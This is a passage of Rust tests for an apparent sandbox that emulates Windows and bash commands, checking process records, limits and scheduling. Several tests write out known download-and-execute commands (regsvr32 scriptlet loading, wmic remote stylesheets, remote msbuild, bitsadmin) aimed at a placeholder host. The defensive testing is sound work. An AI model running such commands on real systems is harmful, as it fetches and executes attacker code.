            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.exit_code, 1619);
    assert!(runbox.host().snapshot().artifacts.is_empty());
}
#[test]
fn remote_msbuild_rejects_http_error_page() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/a.proj",
        NetworkResponse {
            status: 404,
            headers: BTreeMap::new(),
            body: b"<Project><Exec Command=\"echo unexpected\"/></Project>".to_vec(),
        },
    );
    let result = runbox
        .process_request(ProcessIntent {
            program: "msbuild.exe".into(),
            args: vec!["https://example.invalid/a.proj".into()],
            command_line: "msbuild.exe https://example.invalid/a.proj".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(runbox.host().snapshot().artifacts.is_empty());
}
#[test]
fn bitsadmin_rejects_http_error_page() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/missing",
        NetworkResponse {
            status: 404,
            headers: BTreeMap::new(),
            body: b"not found".to_vec(),
        },
    );
    let result = runbox
        .process_request(ProcessIntent {
            program: "bitsadmin.exe".into(),
            args: vec![
                "/transfer".into(),
                "job".into(),
                "https://example.invalid/missing".into(),
                "C:\\Temp\\missing".into(),
            ],
            command_line:
                "bitsadmin.exe /transfer job https://example.invalid/missing C:\\Temp\\missing"
                    .into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(result
        .stderr_lines()
        .iter()
        .any(|line| line.contains("404")));
    assert!(runbox.host().virtual_file(r"C:\Temp\missing").is_none());
}
#[test]
fn remote_wmic_rejects_http_error_stylesheet() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/a.xsl",
        NetworkResponse {
            status: 404,
            headers: BTreeMap::new(),
            body: b"not found".to_vec(),
        },
    );
    let result = runbox
        .process_request(ProcessIntent {
            program: "wmic.exe".into(),
            args: vec![
                "os".into(),
                "get".into(),
                "name".into(),
                "/format:https://example.invalid/a.xsl".into(),
            ],
            command_line: "wmic.exe os get name /format:https://example.invalid/a.xsl".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(runbox.host().snapshot().artifacts.is_empty());
    assert!(!runbox
        .host()
        .snapshot()
        .trace
        .iter()
        .any(|event| event.message.contains("was retrieved")));
}
#[test]
fn remote_regsvr32_rejects_http_error_scriptlet() {
    let mut runbox = Runbox::default();
    runbox.host_mut().register_network_response(
        "GET",
        "https://example.invalid/a.sct",
        NetworkResponse {
            status: 404,
            headers: BTreeMap::new(),
            body: b"not found".to_vec(),
        },
    );
    let result = runbox
        .process_request(ProcessIntent {
            program: "regsvr32.exe".into(),
            args: vec![
                "/s".into(),
                "/n".into(),
                "/u".into(),
                "/i:https://example.invalid/a.sct".into(),
                "scrobj.dll".into(),
            ],
            command_line: "regsvr32.exe /s /n /u /i:https://example.invalid/a.sct scrobj.dll"
                .into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    assert!(runbox.host().snapshot().artifacts.is_empty());
}
#[test]
fn draining_stops_on_resource_failure_without_discarding_queued_processes() {
    let mut runbox = Runbox::default();
    let request = |program: &str, depth| ProcessIntent {
        program: program.into(),
        args: Vec::new(),
        command_line: program.into(),
        origin: "test".into(),
        depth,
        stdin: Vec::new(),
        current_directory: String::new(),
        causes: Vec::new(),
    };
    let too_deep = runbox.host().limits().max_depth + 1;
    runbox
        .process_intent(request("first.exe", too_deep))
        .unwrap();
    runbox.process_intent(request("second.exe", 0)).unwrap();
    assert!(runbox.drain_pending_processes().is_err());
    assert_eq!(
        runbox.host().processes()[0].state,
        emulator_core::ProcessState::Interrupted
    );
    assert_eq!(
        runbox.host().processes()[1].state,
        emulator_core::ProcessState::Queued
    );
    let pending = runbox.host_mut().take_process_intents();
    assert_eq!(pending.len(), 1);
    assert_eq!(pending[0].program, "second.exe");
    assert_eq!(
        runbox.host().processes()[1].state,
        emulator_core::ProcessState::HandedOff
    );
}

#[test]
fn process_records_preserve_distinct_synchronous_child_identities() {
    let mut runbox = Runbox::default();
    let result = runbox
        .process_request(ProcessIntent {
            program: "cmd.exe".into(),
            args: vec!["/c".into(), "missing.exe & missing.exe".into()],
            command_line: "cmd.exe /c missing.exe & missing.exe".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_ne!(result.exit_code, 0);
    let records = runbox.host().processes();
    assert_eq!(records.len(), 3);
    assert_ne!(records[1].id, records[2].id);
    assert_eq!(records[1].parent, Some(records[0].id));
    assert_eq!(records[2].parent, Some(records[0].id));
    assert_eq!(records[1].state, emulator_core::ProcessState::Exited(1));
    assert_eq!(records[2].state, emulator_core::ProcessState::Exited(1));
}

#[test]
fn interrupted_synchronous_request_does_not_parent_later_requests() {
    let mut runbox = Runbox::default();
    let intent = |depth| ProcessIntent {
        program: "cmd.exe".into(),
        args: vec!["/c".into(), "echo ok".into()],
        command_line: "cmd.exe /c echo ok".into(),
        origin: "test".into(),
        depth,
        stdin: Vec::new(),
        current_directory: String::new(),
        causes: Vec::new(),
    };
    let too_deep = runbox.host().limits().max_depth + 1;
    assert!(runbox.process_request(intent(too_deep)).is_err());
    assert!(runbox.process_request(intent(0)).is_ok());
    let records = runbox.host().processes();
    assert_eq!(records[0].state, emulator_core::ProcessState::Interrupted);
    assert_eq!(records[1].parent, None);
    assert_eq!(records[1].state, emulator_core::ProcessState::Exited(0));
}
#[test]
fn process_records_track_queued_child_and_lifecycle() {
    let mut runbox = Runbox::default();
    let result = runbox
        .process_request(ProcessIntent {
            program: "cmd.exe".into(),
            args: vec!["/c".into(), "start \"title\" cmd.exe /c echo child".into()],
            command_line: "cmd.exe /c start \"title\" cmd.exe /c echo child".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.exit_code, 0);
    let records = runbox.host().processes();
    assert_eq!(records.len(), 2);
    assert_eq!(records[0].state, emulator_core::ProcessState::Exited(0));
    assert_eq!(records[1].parent, Some(records[0].id));
    assert_eq!(records[1].state, emulator_core::ProcessState::Queued);
    runbox.drain_pending_processes().unwrap();
    assert_eq!(
        runbox.host().processes()[1].state,
        emulator_core::ProcessState::Exited(0)
    );
}
#[test]
fn internal_command_dispatch_creates_child_process_records() {
    let mut runbox = Runbox::default();
    let result = runbox
        .process_request(ProcessIntent {
            program: "wmic.exe".into(),
            args: vec![
                "process".into(),
                "call".into(),
                "create".into(),
                "cmd.exe /c echo child".into(),
            ],
            command_line: "wmic.exe process call create cmd.exe /c echo child".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert!(result.stdout_lines().iter().any(|line| line == "child"));
    let records = runbox.host().processes();
    assert_eq!(records.len(), 2);
    assert_eq!(records[1].program, "cmd.exe");
    assert_eq!(records[1].parent, Some(records[0].id));
    assert_eq!(records[1].state, emulator_core::ProcessState::Exited(0));
}

#[test]
fn internal_command_dispatch_obeys_child_process_budget() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_child_processes: 1,
        ..AnalysisLimits::default()
    });
    let result = runbox.process_request(ProcessIntent {
        program: "wmic.exe".into(),
        args: vec![
            "process".into(),
            "call".into(),
            "create".into(),
            "cmd.exe /c echo child".into(),
        ],
        command_line: "wmic.exe process call create cmd.exe /c echo child".into(),
        origin: "test".into(),
        depth: 0,
        stdin: Vec::new(),
        current_directory: String::new(),
        causes: Vec::new(),
    });
    assert!(matches!(
        result,
        Err(emulator_core::HostError::ChildProcessLimit)
    ));
    assert_eq!(runbox.host().processes().len(), 1);
    assert_eq!(
        runbox.host().processes()[0].state,
        emulator_core::ProcessState::Interrupted
    );
}
#[test]
fn top_level_command_and_script_have_process_records() {
    let mut runbox = Runbox::default();
    let result = runbox
        .emulate(RunboxInput::RawCommand("cmd.exe /c missing.exe".into()))
        .unwrap();
    assert_eq!(
        result.snapshot.processes[0].state,
        emulator_core::ProcessState::Exited(1)
    );
    let records = runbox.host().processes();
    assert_eq!(records.len(), 2, "{records:?}");
    assert_eq!(records[0].program, "cmd.exe");
    assert_eq!(records[0].parent, None);
    assert_eq!(records[0].state, emulator_core::ProcessState::Exited(1));
    assert_eq!(records[1].parent, Some(records[0].id));
    assert_eq!(records[1].state, emulator_core::ProcessState::Exited(1));
    runbox
        .emulate(RunboxInput::PowerShellScript("Write-Output 'ok'".into()))
        .unwrap();
    let records = runbox.host().processes();
    assert_eq!(records[2].program, "powershell");
    assert_eq!(records[2].parent, None);
    assert_eq!(records[2].state, emulator_core::ProcessState::Exited(0));
}

#[test]
fn entry_processes_use_separate_bounded_record_budget() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_child_processes: 0,
        max_process_records: 1,
        ..AnalysisLimits::default()
    });
    runbox
        .emulate(RunboxInput::RawCommand("cmd.exe /c echo ok".into()))
        .unwrap();
    let result = runbox.emulate(RunboxInput::RawCommand("cmd.exe /c echo again".into()));
    assert!(matches!(
        result,
        Err(crate::RunboxError::Host(
            emulator_core::HostError::ProcessRecordLimit
        ))
    ));
    assert_eq!(runbox.host().processes().len(), 1);
}

#[test]
fn nested_process_record_limit_stops_execution() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_process_records: 1,
        ..AnalysisLimits::default()
    });
    let result = runbox.emulate(RunboxInput::RawCommand("cmd.exe /c missing.exe".into()));
    assert!(
        matches!(
            result,
            Err(crate::RunboxError::Cmd(cmd_emulator::CmdError::Host(
                emulator_core::HostError::ProcessRecordLimit
            )))
        ),
        "{result:?}"
    );
    assert_eq!(
        runbox.host().processes()[0].state,
        emulator_core::ProcessState::Interrupted
    );
}
#[test]
fn background_dispatch_failure_does_not_interrupt_completed_entry_process() {
    let mut runbox = Runbox::default();
    let too_deep = runbox.host().limits().max_depth + 1;
    runbox
        .process_intent(ProcessIntent {
            program: "first.exe".into(),
            args: Vec::new(),
            command_line: "first.exe".into(),
            origin: "test".into(),
            depth: too_deep,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap();
    assert!(runbox
        .emulate(RunboxInput::RawCommand("cmd.exe /c echo ok".into()))
        .is_err());
    let records = runbox.host().processes();
    assert_eq!(records[0].state, emulator_core::ProcessState::Interrupted);
    assert_eq!(records[1].state, emulator_core::ProcessState::Exited(0));
}
#[test]
fn queued_processes_can_be_dispatched_one_at_a_time_in_fifo_order() {
    let mut runbox = Runbox::default();
    for program in ["first.exe", "second.exe"] {
        runbox
            .process_intent(ProcessIntent {
                program: program.into(),
                args: Vec::new(),
                command_line: program.into(),
                origin: "test".into(),
                depth: 0,
                stdin: Vec::new(),
                current_directory: "C:\\Temp".into(),
                causes: Vec::new(),
            })
            .unwrap();
    }
    assert!(runbox.run_next_process().unwrap());
    assert_eq!(runbox.host().processes()[0].origin, "test");
    assert_eq!(runbox.host().processes()[0].current_directory, "C:\\Temp");
    assert_eq!(
        runbox.host().processes()[0].state,
        emulator_core::ProcessState::Exited(1)
    );
    assert_eq!(
        runbox.host().processes()[1].state,
        emulator_core::ProcessState::Queued
    );
    assert!(runbox.run_next_process().unwrap());
    assert_eq!(
        runbox.host().processes()[1].state,
        emulator_core::ProcessState::Exited(1)
    );
    assert!(!runbox.run_next_process().unwrap());
}

fn scheduled_bash(script: &str) -> ProcessIntent {
    ProcessIntent {
        program: "bash".into(),
        args: vec!["-c".into(), script.into()],
        command_line: format!("bash -c {script}"),
        origin: "scheduler test".into(),
        depth: 0,
        stdin: Vec::new(),
        current_directory: "/tmp".into(),
        causes: Vec::new(),
    }
}

#[test]
fn cooperative_slices_interleave_preserve_output_and_child_parentage() {
    use emulator_core::ProcessState;

    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "printf A >> /tmp/order; printf C >> /tmp/order; missing-program",
        ))
        .unwrap();
    runbox
        .process_intent(scheduled_bash(
            "printf B >> /tmp/order; printf D >> /tmp/order; echo done",
        ))
        .unwrap();

    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(first.result.is_none());
    assert_eq!(runbox.host().processes()[0].state, ProcessState::Suspended);
    let second = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(second.result.is_none());
    assert_ne!(first.id, second.id);
    assert_eq!(runbox.host().processes()[1].state, ProcessState::Suspended);
    assert_eq!(
        runbox.run_next_process_slice().unwrap().unwrap().id,
        first.id
    );
    assert_eq!(
        runbox.run_next_process_slice().unwrap().unwrap().id,
        second.id
    );
    assert_eq!(
        runbox.host_mut().read_file("/tmp/order", Engine::Runbox, 0),
        Some(b"ABCD".to_vec())
    );

    let finished_first = runbox.run_next_process_slice().unwrap().unwrap();
    assert_eq!(finished_first.id, first.id);
    assert_ne!(finished_first.result.unwrap().exit_code, 0);
    let finished_second = runbox.run_next_process_slice().unwrap().unwrap();
    assert_eq!(finished_second.id, second.id);
    assert_eq!(finished_second.result.unwrap().stdout, b"done\n");
    let processes = runbox.host().processes();
    assert!(processes.iter().any(|process| {
        process.program == "missing-program" && process.parent == Some(first.id)
    }));
    assert!(runbox.run_next_process_slice().unwrap().is_none());
}

#[test]
fn cooperative_slices_yield_inside_bash_brace_groups() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "{ printf A >> /tmp/order; printf C >> /tmp/order; }; echo done",
        ))
        .unwrap();
    runbox
        .process_intent(scheduled_bash(
            "printf B >> /tmp/order; printf D >> /tmp/order",
        ))
        .unwrap();

    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(first.result.is_none());
    assert_eq!(
        runbox.host_mut().read_file("/tmp/order", Engine::Runbox, 0),
        Some(b"A".to_vec())
    );
    let second = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(second.result.is_none());
    assert_ne!(first.id, second.id);
    assert_eq!(
        runbox.run_next_process_slice().unwrap().unwrap().id,
        first.id
    );
    assert_eq!(
        runbox.run_next_process_slice().unwrap().unwrap().id,
        second.id
    );
    assert_eq!(
        runbox.host_mut().read_file("/tmp/order", Engine::Runbox, 0),
        Some(b"ABCD".to_vec())
    );
    let completed = runbox.run_next_process_slice().unwrap().unwrap();
    assert_eq!(completed.id, first.id);
    assert_eq!(completed.result.unwrap().stdout, b"done\n");
}

#[test]
fn cooperative_bash_function_body_yields_between_pipelines() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "f() { printf A >> /tmp/function-order; printf B >> /tmp/function-order; }; f; echo done",
        ))
        .unwrap();
    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(first.result.is_none());
    let function = runbox.run_next_process_slice().unwrap().unwrap();
    assert_eq!(function.id, first.id);
    assert!(function.result.is_none());
    assert_eq!(
        runbox
            .host_mut()
            .read_file("/tmp/function-order", Engine::Runbox, 0),
        Some(b"A".to_vec())
    );
    let result = loop {
        if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
            break result;
        }
    };
    assert_eq!(result.stdout, b"done\n");
    assert_eq!(
        runbox.host().virtual_file("/tmp/function-order"),
        Some(&b"AB"[..])
    );
}

#[test]
fn cooperative_bash_pipeline_stage_waits_for_background_child() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "{ false & wait \"$!\"; echo \"status:$?\"; } | cat",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    for _ in 0..32 {
        let Some(slice) = runbox.run_next_process_slice().unwrap() else {
            break;
        };
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    assert_eq!(result.unwrap().stdout, b"status:1\n");
    assert!(runbox
        .host()
        .processes()
        .iter()
        .any(|process| process.parent == Some(parent)));
}

#[test]
fn interrupted_bash_pipeline_releases_its_input_buffer() {
    let script = "printf hello | cat";
    let mut runbox = Runbox::new_linux(AnalysisLimits {
        max_accounted_memory_bytes: Some(script.len() + 5),
        ..AnalysisLimits::default()
    });
    runbox.process_intent(scheduled_bash(script)).unwrap();
    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(first.result.is_none());
    assert_eq!(
        runbox.host().memory_budget().unwrap().used(),
        script.len() + 5
    );
    assert!(runbox.interrupt_suspended_process(first.id).unwrap());
    assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
}

#[test]
fn cooperative_bash_pipeline_yields_within_stages() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "{ printf A >> /tmp/pipeline-order; printf B >> /tmp/pipeline-order; printf done; } | cat",
        ))
        .unwrap();
    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(first.result.is_none());
    assert_eq!(
        runbox.host().virtual_file("/tmp/pipeline-order"),
        Some(&b"A"[..])
    );
    let result = loop {
        if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
            break result;
        }
    };
    assert_eq!(result.stdout, b"done");
    assert_eq!(
        runbox.host().virtual_file("/tmp/pipeline-order"),
        Some(&b"AB"[..])
    );
}

#[test]
fn cooperative_bash_input_redirected_compounds_yield_between_pipelines() {
    for compound in [
        "for x in one; do printf A >> /tmp/compound-order; printf B >> /tmp/compound-order; done",
        "if true; then printf A >> /tmp/compound-order; printf B >> /tmp/compound-order; fi",
        "case x in x) printf A >> /tmp/compound-order; printf B >> /tmp/compound-order;; esac",
        "while read -r value; do printf A >> /tmp/compound-order; printf B >> /tmp/compound-order; done",
        "for ((i=0; i<1; i++)); do printf A >> /tmp/compound-order; printf B >> /tmp/compound-order; done",
    ] {
        let mut runbox = Runbox::new_linux(AnalysisLimits::default());
        runbox
            .process_intent(scheduled_bash(&format!("{compound} <<< one")))
            .unwrap();
        let mut saw_first = false;
        let mut complete = false;
        for _ in 0..32 {
            let slice = runbox.run_next_process_slice().unwrap().unwrap();
            if runbox.host().virtual_file("/tmp/compound-order") == Some(&b"A"[..]) {
                saw_first = true;
                assert!(slice.result.is_none(), "{compound}");
            }
            if slice.result.is_some() {
                complete = true;
                break;
            }
        }
        assert!(saw_first && complete, "{compound}");
        assert_eq!(
            runbox.host().virtual_file("/tmp/compound-order"),
            Some(&b"AB"[..]),
            "{compound}"
        );
    }
}

#[test]
fn cooperative_bash_input_redirected_compound_waits_for_child() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "for x in one; do false & wait \"$!\"; read -r value; echo \"$value:$?\"; done <<< hello",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    for _ in 0..32 {
        let Some(slice) = runbox.run_next_process_slice().unwrap() else {
            break;
        };
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    assert_eq!(result.unwrap().stdout, b"hello:0\n");
    assert!(runbox
        .host()
        .processes()
        .iter()
        .any(|process| process.parent == Some(parent)));
}

#[test]
fn cooperative_bash_input_redirected_groups_yield_and_restore_stdin() {
    for (open, close) in [("{", "}"), ("(", ")")] {
        let mut runbox = Runbox::new_linux(AnalysisLimits::default());
        runbox
            .host_mut()
            .add_virtual_file("/tmp/group-input", b"redirected\n")
            .unwrap();
        let mut intent = scheduled_bash(&format!(
            "{open} read -r value; printf \"$value\" >> /tmp/group-order; {close} < /tmp/group-input; read -r value; echo \"$value\""
        ));
        intent.stdin = b"original\n".to_vec();
        runbox.process_intent(intent).unwrap();
        assert!(runbox
            .run_next_process_slice()
            .unwrap()
            .unwrap()
            .result
            .is_none());
        assert_eq!(runbox.host().virtual_file("/tmp/group-order"), None);
        let result = loop {
            if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
                break result;
            }
        };
        assert_eq!(result.stdout, b"original\n");
        assert_eq!(
            runbox.host().virtual_file("/tmp/group-order"),
            Some(&b"redirected"[..])
        );
    }
}

#[test]
fn cooperative_bash_function_with_input_redirection_yields_and_restores_stdin() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file("/tmp/function-input", b"redirected\n")
        .unwrap();
    let mut intent = scheduled_bash(
        "f() { read -r value; printf \"$value\" >> /tmp/function-input-order; }; f < /tmp/function-input; read -r value; echo \"$value\"",
    );
    intent.stdin = b"original\n".to_vec();
    runbox.process_intent(intent).unwrap();
    assert!(runbox
        .run_next_process_slice()
        .unwrap()
        .unwrap()
        .result
        .is_none());
    assert!(runbox
        .run_next_process_slice()
        .unwrap()
        .unwrap()
        .result
        .is_none());
    assert_eq!(
        runbox.host().virtual_file("/tmp/function-input-order"),
        None
    );
    let result = loop {
        if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
            break result;
        }
    };
    assert_eq!(result.stdout, b"original\n");
    assert_eq!(
        runbox.host().virtual_file("/tmp/function-input-order"),
        Some(&b"redirected"[..])
    );
}

#[test]
fn cooperative_bash_function_with_assignment_prefix_yields() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "f() { printf \"$value:$1;\" >> /tmp/function-prefix; printf B >> /tmp/function-prefix; }; value=old; value=new f \"$value\"; echo \"$value\"",
        ))
        .unwrap();
    assert!(runbox
        .run_next_process_slice()
        .unwrap()
        .unwrap()
        .result
        .is_none());
    assert!(runbox
        .run_next_process_slice()
        .unwrap()
        .unwrap()
        .result
        .is_none());
    assert!(runbox
        .run_next_process_slice()
        .unwrap()
        .unwrap()
        .result
        .is_none());
    assert_eq!(
        runbox.host().virtual_file("/tmp/function-prefix"),
        Some(&b"new:old;"[..])
    );
    let result = loop {
        if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
            break result;
        }
    };
    assert_eq!(result.stdout, b"new\n");
    assert_eq!(
        runbox.host().virtual_file("/tmp/function-prefix"),
        Some(&b"new:old;B"[..])
    );
}

#[test]
fn cooperative_bash_function_waits_for_its_background_job() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "f() { false & wait \"$!\"; echo \"function:$1:$?\"; }; f argument; echo done",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    for _ in 0..32 {
        let Some(slice) = runbox.run_next_process_slice().unwrap() else {
            break;
        };
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    assert_eq!(result.unwrap().stdout, b"function:argument:1\ndone\n");
    assert!(runbox
        .host()
        .processes()
        .iter()
        .any(|process| process.parent == Some(parent)));
}

#[test]
fn cooperative_bash_if_conditions_yield_between_pipelines() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "if printf A >> /tmp/if-order; printf B >> /tmp/if-order; true; \
             then echo yes; fi; echo done",
        ))
        .unwrap();
    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(first.result.is_none());
    assert_eq!(
        runbox
            .host_mut()
            .read_file("/tmp/if-order", Engine::Runbox, 0),
        Some(b"A".to_vec())
    );
    let result = loop {
        if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
            break result;
        }
    };
    assert_eq!(result.stdout, b"yes\ndone\n");
    assert_eq!(
        runbox.host().virtual_file("/tmp/if-order"),
        Some(&b"AB"[..])
    );
}

#[test]
fn cooperative_bash_if_preserves_branch_flow_and_status() {
    for (script, expected, status) in [
        ("if false; then echo wrong; elif echo condition; true; then echo selected; else echo wrong; fi", "condition\nselected\n", 0),
        ("if false; then echo wrong; else echo fallback; fi", "fallback\n", 0),
        ("if false; then echo wrong; fi; echo $?", "0\n", 0),
        ("if true; then false; fi; echo $?", "1\n", 0),
        ("! if false; then echo wrong; fi; echo $?", "1\n", 0),
        ("if exit 7; then echo wrong; fi; echo wrong", "", 7),
        ("for x in a b; do if true; then echo \"$x\"; break; fi; done; echo after", "a\nafter\n", 0),
    ] {
        for scheduled in [false, true] {
            let mut runbox = Runbox::new_linux(AnalysisLimits::default());
            let intent = scheduled_bash(script);
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                loop {
                    if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
                        break result;
                    }
                }
            } else {
                runbox.process_request(intent).unwrap().unwrap()
            };
            assert_eq!(result.stdout, expected.as_bytes(), "{script}, scheduled={scheduled}");
            assert_eq!(result.exit_code, status, "{script}, scheduled={scheduled}");
        }
    }
}

#[test]
fn cooperative_if_condition_waits_for_background_child() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "if true & wait \"$!\"; then echo selected; fi",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    for _ in 0..32 {
        let Some(slice) = runbox.run_next_process_slice().unwrap() else {
            break;
        };
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    assert_eq!(result.unwrap().stdout, b"selected\n");
    assert!(runbox
        .host()
        .processes()
        .iter()
        .any(|process| process.parent == Some(parent)));
}

#[test]
fn cooperative_bash_case_body_yields_between_pipelines() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "case x in x) printf A >> /tmp/case-order; printf B >> /tmp/case-order;; esac; echo done",
        ))
        .unwrap();
    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(first.result.is_none());
    assert_eq!(
        runbox
            .host_mut()
            .read_file("/tmp/case-order", Engine::Runbox, 0),
        Some(b"A".to_vec())
    );
    let result = loop {
        if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
            break result;
        }
    };
    assert_eq!(result.stdout, b"done\n");
    assert_eq!(
        runbox.host().virtual_file("/tmp/case-order"),
        Some(&b"AB"[..])
    );
}

#[test]
fn cooperative_bash_case_preserves_matching_flow_and_status() {
    for (script, expected) in [
        (
            "case ab in a*) echo matched;; *) echo wrong;; esac",
            "matched\n",
        ),
        ("case x in y) echo wrong;; esac; echo $?", "0\n"),
        ("! case x in y) echo wrong;; esac; echo $?", "1\n"),
        (
            "value=before; case x in x) value=after;; esac; echo \"$value\"",
            "after\n",
        ),
        (
            "for x in a b; do case \"$x\" in a) echo first; break;; esac; done; echo after",
            "first\nafter\n",
        ),
    ] {
        for scheduled in [false, true] {
            let mut runbox = Runbox::new_linux(AnalysisLimits::default());
            let intent = scheduled_bash(script);
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                loop {
                    if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
                        break result;
                    }
                }
            } else {
                runbox.process_request(intent).unwrap().unwrap()
            };
            assert_eq!(
                result.stdout,
                expected.as_bytes(),
                "{script}, scheduled={scheduled}"
            );
            assert_eq!(result.exit_code, 0, "{script}, scheduled={scheduled}");
        }
    }
}

#[test]
fn cooperative_case_waits_for_background_child() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "case x in x) true & wait \"$!\"; echo \"$?\";; esac",
        ))
        .unwrap();
    let parent = runbox.run_next_process_slice().unwrap().unwrap().id;
    let mut result = None;
    for _ in 0..32 {
        let Some(slice) = runbox.run_next_process_slice().unwrap() else {
            break;
        };
        if slice.id == parent && slice.result.is_some() {
            result = slice.result;
        }
    }
    assert_eq!(result.unwrap().stdout, b"0\n");
    assert!(runbox
        .host()
        .processes()
        .iter()
        .any(|process| process.parent == Some(parent)));
}

#[test]
fn cooperative_arithmetic_for_loop_yields_between_iterations() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .process_intent(scheduled_bash(
            "for ((i=0; i<2; i++)); do printf \"$i\" >> /tmp/arithmetic-order; done; echo \"$i\"",
        ))
        .unwrap();
    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(first.result.is_none());
    assert_eq!(
        runbox
            .host_mut()
            .read_file("/tmp/arithmetic-order", Engine::Runbox, 0),
        Some(b"0".to_vec())
    );
    let result = loop {
        if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
            break result;
        }
    };
    assert_eq!(result.stdout, b"2\n");
    assert_eq!(
        runbox.host().virtual_file("/tmp/arithmetic-order"),
        Some(&b"01"[..])
    );
}

#[test]
fn cooperative_arithmetic_for_loops_preserve_flow_and_limits() {
    for (script, limit, expected, status) in [
        (
            "for ((i=0; i<2; i++)); do echo \"$i\"; continue; done; echo \"$i\"",
            8,
            "0\n1\n2\n",
            0,
        ),
        (
            "for ((i=0; i<2; i++)); do break; done; echo \"$i\"",
            8,
            "0\n",
            0,
        ),
        (
            "for ((i=0; ; i++)); do break; done; echo \"$i\"",
            8,
            "0\n",
            0,
        ),
        (
            "for ((i=9; i<0; i++)); do echo wrong; done; echo \"$i\"",
            8,
            "9\n",
            0,
        ),
        (
            "! for ((i=0; i<0; i++)); do echo wrong; done; echo $?",
            8,
            "1\n",
            0,
        ),
        (
            "for ((i=0; i<2; i++)); do exit 7; done; echo wrong",
            8,
            "",
            7,
        ),
        (
